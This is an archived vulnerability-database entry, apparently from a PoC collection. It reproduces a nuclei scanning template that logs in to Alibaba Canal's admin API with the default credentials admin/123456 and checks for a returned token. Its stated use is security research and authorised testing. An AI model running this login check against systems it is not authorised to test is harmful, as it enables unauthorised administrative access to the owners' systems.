---
title: 'canal-default-login: Alibaba Canal Default Login'
cve: ''
severity: 高危
type: ''
vendor: 阿里云
product: Alibaba Canal
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/alibaba/canal-default-login.yaml
biupoc_url: https://poc.biu.life/ti/nLas7E6Chal7lFF0Ybh9r88o6hxy9-XyTf2axzqkMGfZNfdl0YT1qyREO10by8c9CawXmHdi0Te3m92bYHoi
references:
- https://github.com/0xmaximus/final_freaking_nuclei_templates/blob/main/canal-default-login.yaml
- https://github.com/projectdiscovery/nuclei-templates
- https://github.com/alibaba/canal
- https://github.com/alibaba/canal/wiki/Canal-Admin-ServerGuide
---

# canal-default-login: Alibaba Canal Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/nLas7E6Chal7lFF0Ybh9r88o6hxy9-XyTf2axzqkMGfZNfdl0YT1qyREO10by8c9CawXmHdi0Te3m92bYHoi) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Alibaba Canal
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

An Alibaba Canal default login was discovered.

## PoC

```yaml
id: canal-default-login

info:
  name: Alibaba Canal Default Login
  author: pdteam
  severity: high
  description: An Alibaba Canal default login was discovered.
  reference:
    - https://github.com/alibaba/canal/wiki/ClientAdapter
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:L
    cvss-score: 8.3
    cwe-id: CWE-522
  metadata:
    max-request: 1
  tags: canal,alibaba,default-login,vuln

http:
  - raw:
      - |
        POST /api/v1/user/login HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/json

        {"username":"{{user}}","password":"{{pass}}"}

    attack: pitchfork
    payloads:
      user:
        - admin
      pass:
        - 123456

    matchers-condition: and
    matchers:
      - type: status
        status:
          - 200

      - type: word
        condition: and
        words:
          - 'data":{"token"'
          - '"code":20000'
# digest: 4b0a00483046022100fac00e2ece2fa4599c4c8b787230f8b6588c673566a2b01f925fa9e33cdd30ce0221009318ab62fb1557d9f771a534ce6fb3a27558077322fb03aa9f60b07e69dbd1df:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_canal-default-login-alibaba-canal-default-login.yaml`](../../pocs/2025/2025_canal-default-login-alibaba-canal-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/alibaba/canal-default-login.yaml
- https://github.com/0xmaximus/final_freaking_nuclei_templates/blob/main/canal-default-login.yaml
- https://github.com/projectdiscovery/nuclei-templates
- https://github.com/alibaba/canal
- https://github.com/alibaba/canal/wiki/Canal-Admin-ServerGuide
